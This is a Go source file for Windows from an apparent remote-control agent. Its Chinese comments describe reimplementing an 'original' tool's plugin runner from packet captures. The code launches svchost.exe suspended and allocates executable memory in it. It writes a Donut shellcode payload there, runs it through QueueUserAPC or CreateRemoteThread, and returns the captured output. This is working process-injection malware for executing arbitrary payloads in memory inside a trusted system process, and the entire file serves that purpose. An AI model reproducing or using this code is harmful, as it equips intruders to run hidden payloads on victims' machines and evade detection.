//go:build windows

package agent

import (
	"bytes"
	"errors"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

// 原版 Windows PluginRun 行为（依据原版抓包 + 内存观测）：
//   - Z1 = hex(go-donut 载荷：loader shellcode + DonutInstance/Module)，用于内存执行 exe/dll/.net；
//   - Z2 = 宿主进程路径（原版服务端固定 C:/Windows/System32/svchost.exe）；
//   - Z3 = 插件参数，追加到宿主命令行（Donut loader 从 PEB 命令行读取参数）；
//   - Z4 = "true" 表示 .net（Donut 载荷内已带 ModType，执行路径相同）。
//
// 做法：以 CREATE_SUSPENDED 启动 Z2（命令行 = Z2 + " " + Z3，stdout/stderr 重定向到管道），
// 把 Donut 载荷写入目标进程并 QueueUserAPC 到主线程，ResumeThread 后等待进程退出，
// 返回捕获到的 stdout+stderr；输出为空返回 "no stdOut"（与 Linux PluginRun 一致）。

var (
	modKernel32Plugin       = syscall.NewLazyDLL("kernel32.dll")
	procVirtualAllocEx      = modKernel32Plugin.NewProc("VirtualAllocEx")
	procWriteProcessMemory  = modKernel32Plugin.NewProc("WriteProcessMemory")
	procQueueUserAPC        = modKernel32Plugin.NewProc("QueueUserAPC")
	procResumeThread        = modKernel32Plugin.NewProc("ResumeThread")
	procCreateRemoteThread  = modKernel32Plugin.NewProc("CreateRemoteThread")
	procWaitForSingleObject = modKernel32Plugin.NewProc("WaitForSingleObject")
	procTerminateProcess    = modKernel32Plugin.NewProc("TerminateProcess")
)

const (
	createSuspended   = 0x00000004
	memCommitReserve  = 0x00003000
	pageExecuteReadWr = 0x00000040
)

func runPluginPlatform(data []byte, name, procArg, _ string) (string, error) {
	if len(data) == 0 {
		return "", errors.New("empty plugin payload")
	}
	target := name
	if target == "" {
		target = `C:/Windows/System32/svchost.exe`
	}
	return runDonutInjected(target, procArg, data)
}

func runDonutInjected(target, procArg string, data []byte) (string, error) {
	sa := &syscall.SecurityAttributes{Length: uint32(unsafe.Sizeof(syscall.SecurityAttributes{})), InheritHandle: 1}
	var inR, inW, outR, outW syscall.Handle
	if err := syscall.CreatePipe(&inR, &inW, sa, 0); err != nil {
		return "", err
	}
	if err := syscall.CreatePipe(&outR, &outW, sa, 0); err != nil {
		_ = syscall.CloseHandle(inR)
		_ = syscall.CloseHandle(inW)
		return "", err
	}
	closeAll := func(hs ...syscall.Handle) {
		for _, h := range hs {
			if h != 0 {
				_ = syscall.CloseHandle(h)
			}
		}
	}
	fail := func(err error) (string, error) {
		closeAll(inR, inW, outR, outW)
		return "", err
	}

	app, err := syscall.UTF16PtrFromString(target)
	if err != nil {
		return fail(err)
	}
	cmdStr := target
	if procArg != "" {
		cmdStr += " " + procArg
	}
	cmdLine, err := syscall.UTF16PtrFromString(cmdStr)
	if err != nil {
		return fail(err)
	}
	si := &syscall.StartupInfo{}
	si.Cb = uint32(unsafe.Sizeof(*si))
	si.Flags = 0x00000100 // STARTF_USESTDHANDLES
	si.StdInput = inR
	si.StdOutput = outW
	si.StdErr = outW
	var pi syscall.ProcessInformation
	startErr := syscall.CreateProcess(app, cmdLine, nil, nil, true, createSuspended, nil, nil, si, &pi)
	// 关闭父进程不再需要的写端/读端：子进程持有 inR/outW 的副本，父进程保留 outR 读取
	closeAll(inR, inW, outW)
	if startErr != nil {
		return "", startErr
	}
	proc, thread := pi.Process, pi.Thread
	defer func() {
		closeAll(thread, proc)
	}()

	// 读取子进程输出
	var outBuf bytes.Buffer
	var outMu sync.Mutex
	readDone := make(chan struct{})
	go func() {
		defer close(readDone)
		buf := make([]byte, 4096)
		for {
			var n uint32
			err := syscall.ReadFile(outR, buf, &n, nil)
			if n > 0 {
				outMu.Lock()
				outBuf.Write(buf[:n])
				outMu.Unlock()
			}
			if err != nil || n == 0 {
				return
			}
		}
	}()

	// 写入 shellcode：VirtualAllocEx RWX → WriteProcessMemory → QueueUserAPC(主线程) → ResumeThread
	addr, _, e1 := procVirtualAllocEx.Call(uintptr(proc), 0, uintptr(len(data)), memCommitReserve, pageExecuteReadWr)
	if addr == 0 {
		terminateQuiet(proc)
		return "", errors.New("VirtualAllocEx failed: " + e1.Error())
	}
	var written uintptr
	ok, _, e2 := procWriteProcessMemory.Call(uintptr(proc), addr, uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)), uintptr(unsafe.Pointer(&written)))
	if ok == 0 || int(written) != len(data) {
		terminateQuiet(proc)
		return "", errors.New("WriteProcessMemory failed: " + e2.Error())
	}
	apcOK, _, _ := procQueueUserAPC.Call(addr, uintptr(thread), 0)
	if apcOK == 0 {
		// 回退：远程线程执行（不依赖主线程 APC）
		var tid uint32
		rth, _, e3 := procCreateRemoteThread.Call(uintptr(proc), 0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&tid)))
		if rth == 0 {
			terminateQuiet(proc)
			return "", errors.New("QueueUserAPC/CreateRemoteThread failed: " + e3.Error())
		}
		_ = syscall.CloseHandle(syscall.Handle(rth))
	}
	_, _, _ = procResumeThread.Call(uintptr(thread))

	// 等待宿主进程退出（插件执行完成）。Donut loader 在 APC 中运行；完成后主线程继续走宿主入口退出。
	// 给较长上限避免个别插件长时间运行时被误杀。
	waitRes, _, _ := procWaitForSingleObject.Call(uintptr(proc), 300000)
	if waitRes == 0x102 { // WAIT_TIMEOUT
		terminateQuiet(proc)
	}

	// 收尾：等待输出读完；若子进程句柄被后代继承导致管道不 EOF，关闭读端解除阻塞
	select {
	case <-readDone:
	case <-time.After(800 * time.Millisecond):
		_ = syscall.CloseHandle(outR)
		<-readDone
	}
	_ = syscall.CloseHandle(outR)
	outMu.Lock()
	out := outBuf.String()
	outMu.Unlock()
	if len(out) == 0 {
		return "", pluginNoStdout()
	}
	return out, nil
}

func terminateQuiet(proc syscall.Handle) {
	if proc != 0 {
		_, _, _ = procTerminateProcess.Call(uintptr(proc), 1)
	}
}
